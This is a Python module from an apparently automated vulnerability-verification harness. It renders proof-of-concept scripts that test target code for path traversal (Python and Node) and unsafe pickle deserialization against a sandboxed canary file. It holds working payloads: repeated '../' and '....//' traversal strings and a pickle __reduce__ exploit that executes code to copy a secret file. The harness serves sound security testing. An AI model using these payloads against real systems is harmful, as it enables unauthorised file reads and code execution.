"""Deterministic per-class PoC templates (Day 1: no LLM-written PoCs).

Each template renders a self-contained PoC script that:

1. imports the target module from the read-only target mount (any failure
   here is a *harness* failure: the script dies without a result line, which
   the Prover classifies as ``poc-error`` — never as a refutation);
2. exercises the claimed entry function with attack payloads that try to
   reach the canary planted *outside* the target tree (``$SM_CANARY``);
3. records what the target actually did (return values, exceptions and where
   they were raised, files it opened — via ``sys.addaudithook`` in Python and
   ``fs`` wrappers in Node) and prints one ``SENTRYMESH_RESULT_<nonce>`` JSON
   line as the very last thing it does.

The PoC never reads the canary *content* itself and never contains the
canary token; a canary hit can only come from the target's own behaviour.
"""
from __future__ import annotations

import json

_PY_PRELUDE = r'''
import importlib.util, json, os, sys, traceback
NONCE = os.environ.pop("SM_RESULT_NONCE", "")
TARGET = os.environ["SM_TARGET"]
CANARY_DIR = os.environ["SM_CANARY"]
SCRATCH = os.environ["SM_SCRATCH"]
MODULE_REL = __MODULE_REL__
FUNC = __FUNC__
CANARY_PATH = os.path.join(CANARY_DIR, "secret.txt")
MOD_PATH = os.path.realpath(os.path.join(TARGET, MODULE_REL))

def emit(d):
    sys.stdout.flush()
    print("SENTRYMESH_RESULT_" + NONCE + " " + json.dumps(d, default=repr), flush=True)

_TRACE = {"on": False, "opened": [], "events": []}
def _hook(event, args):
    if not _TRACE["on"]:
        return
    if event == "open" and args and isinstance(args[0], (str, bytes, os.PathLike)):
        _TRACE["opened"].append(os.fsdecode(args[0]))
    elif event in ("exec", "os.system", "subprocess.Popen", "os.exec", "os.posix_spawn"):
        _TRACE["events"].append(event)
sys.addaudithook(_hook)

# --- harness phase: errors here are PoC errors, not verdicts ---
sys.path.insert(0, os.path.dirname(MOD_PATH))
_spec = importlib.util.spec_from_file_location("sm_target_module", MOD_PATH)
_mod = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_mod)
fn = getattr(_mod, FUNC)
if not callable(fn):
    raise TypeError("harness: %s is not callable" % FUNC)

def raised_in_target(exc):
    # Exercised = the traceback goes deeper than our own call site, i.e. the
    # exception came from inside the target function (or what it called),
    # not from the call itself (e.g. a TypeError for a wrong arity).
    frames = traceback.extract_tb(exc.__traceback__)
    return len(frames) > 1

def call(*args):
    _TRACE["on"] = True
    _TRACE["opened"] = []
    _TRACE["events"] = []
    rec = {}
    try:
        out = fn(*args)
        _TRACE["on"] = False
        rec.update(outcome="returned", returned_type=type(out).__name__,
                   returned_len=len(out) if hasattr(out, "__len__") else None)
        print("[poc] target returned: %r" % (out if not isinstance(out, (bytes, str)) else out[:400]))
    except Exception as e:
        _TRACE["on"] = False  # stop tracing before our own traceback handling opens files
        rec.update(outcome="raised", exc_type=type(e).__name__, exc_msg=str(e)[:300],
                   raised_in_target=raised_in_target(e))
        print("[poc] target raised %s: %s" % (type(e).__name__, str(e)[:300]))
    finally:
        _TRACE["on"] = False
    rec["opened"] = list(_TRACE["opened"])
    rec["events"] = list(_TRACE["events"])
    return rec
'''

_PY_PATH_TRAVERSAL = r'''
canary_rel = os.path.relpath(CANARY_PATH, os.sep)
payloads = [
    "../" * 24 + canary_rel,          # deep relative escape
    CANARY_PATH,                      # absolute path (os.path.join discards BASE)
    "....//" * 24 + canary_rel,       # survives naive "../" stripping
]
canary_readable = os.access(CANARY_PATH, os.R_OK)   # control: canary exists for this uid
trials = []
for p in payloads:
    print("[poc] calling %s(%r)" % (FUNC, p))
    r = call(p)
    r["payload"] = p
    trials.append(r)
emit({"harness_ok": True, "vuln_class": "path-traversal", "function": FUNC,
      "canary_path": CANARY_PATH, "canary_readable": canary_readable, "trials": trials})
'''

_PY_PICKLE = r'''
import base64, pickle
ENCODING = __ENCODING__
MARKER = os.path.join(SCRATCH, "pwned.txt")

class Exploit:
    def __reduce__(self):
        code = ("import os;open(os.path.join(os.environ['SM_SCRATCH'],'pwned.txt'),'w')"
                ".write(open(os.path.join(os.environ['SM_CANARY'],'secret.txt')).read())")
        return (exec, (code,))

def enc(b):
    return base64.b64encode(b).decode() if ENCODING == "base64" else b

if os.path.exists(MARKER):
    raise RuntimeError("harness: marker exists before the attack")
canary_readable = os.access(CANARY_PATH, os.R_OK)
print("[poc] control: benign pickle through %s" % FUNC)
control = call(enc(pickle.dumps({"sm_control": 1})))
print("[poc] attack: __reduce__ payload through %s" % FUNC)
attack = call(enc(pickle.dumps(Exploit())))
emit({"harness_ok": True, "vuln_class": "pickle-deserialization", "function": FUNC, "encoding": ENCODING,
      "canary_readable": canary_readable, "control": control, "attack": attack,
      "marker_written": os.path.exists(MARKER)})
'''

_JS_PATH_TRAVERSAL = r'''
'use strict';
const path = require('path');
const fs = require('fs');
const NONCE = process.env.SM_RESULT_NONCE || '';
delete process.env.SM_RESULT_NONCE;
const TARGET = process.env.SM_TARGET;
const CANARY_DIR = process.env.SM_CANARY;
const MODULE_REL = __MODULE_REL__;
const FUNC = __FUNC__;
const CANARY_PATH = path.join(CANARY_DIR, 'secret.txt');
const MOD_PATH = fs.realpathSync(path.join(TARGET, MODULE_REL));
function emit(d) { process.stdout.write('SENTRYMESH_RESULT_' + NONCE + ' ' + JSON.stringify(d) + '\n'); }

// trace file opens made by the target (wrap before the target is required)
const trace = { on: false, opened: [] };
for (const name of ['readFileSync', 'openSync', 'readFile', 'createReadStream', 'open']) {
  const orig = fs[name];
  if (typeof orig !== 'function') continue;
  fs[name] = function (p, ...rest) {
    if (trace.on) trace.opened.push(String(p));
    return orig.call(this, p, ...rest);
  };
}

// --- harness phase: errors here are PoC errors, not verdicts ---
const mod = require(MOD_PATH);
const fn = mod[FUNC];
if (typeof fn !== 'function') throw new Error('harness: export ' + FUNC + ' is not a function');

function call(arg) {
  trace.on = true; trace.opened = [];
  const rec = {};
  try {
    const out = fn(arg);
    rec.outcome = 'returned';
    rec.returned_type = typeof out;
    rec.returned_len = out && out.length !== undefined ? out.length : null;
    console.log('[poc] target returned: ' + String(out).slice(0, 400));
  } catch (e) {
    rec.outcome = 'raised';
    rec.exc_type = (e && e.name) || typeof e;
    rec.exc_msg = String((e && e.message) || e).slice(0, 300);
    // exercised = the stack passes through the target module's own code
    rec.raised_in_target = String((e && e.stack) || '').includes(MOD_PATH);
    console.log('[poc] target raised ' + rec.exc_type + ': ' + rec.exc_msg);
  } finally { trace.on = false; }
  rec.opened = trace.opened.slice();
  return rec;
}

const canaryRel = path.relative(path.parse(CANARY_PATH).root, CANARY_PATH);
const payloads = ['../'.repeat(24) + canaryRel, CANARY_PATH, '....//'.repeat(24) + canaryRel];
let canaryReadable = true;
try { fs.accessSync(CANARY_PATH, fs.constants.R_OK); } catch (e) { canaryReadable = false; }
const trials = [];
for (const p of payloads) {
  console.log('[poc] calling ' + FUNC + '(' + JSON.stringify(p) + ')');
  const r = call(p); r.payload = p; trials.push(r);
}
emit({ harness_ok: true, vuln_class: 'js-path-traversal', function: FUNC,
       canary_path: CANARY_PATH, canary_readable: canaryReadable, trials });
'''


def _fill(tpl: str, **values: str) -> str:
    for k, v in values.items():
        tpl = tpl.replace(f"__{k}__", json.dumps(v))
    return tpl


def render(vuln_class: str, *, module_rel: str, func: str, encoding: str = "raw") -> tuple[str, str]:
    """Return (language, poc_source) for one PoC revision."""
    if vuln_class == "path-traversal":
        return "python", _fill(_PY_PRELUDE + _PY_PATH_TRAVERSAL, MODULE_REL=module_rel, FUNC=func)
    if vuln_class == "pickle-deserialization":
        return "python", _fill(_PY_PRELUDE + _PY_PICKLE, MODULE_REL=module_rel, FUNC=func, ENCODING=encoding)
    if vuln_class == "js-path-traversal":
        return "node", _fill(_JS_PATH_TRAVERSAL, MODULE_REL=module_rel, FUNC=func)
    raise ValueError(f"no PoC template for vuln_class {vuln_class!r}")
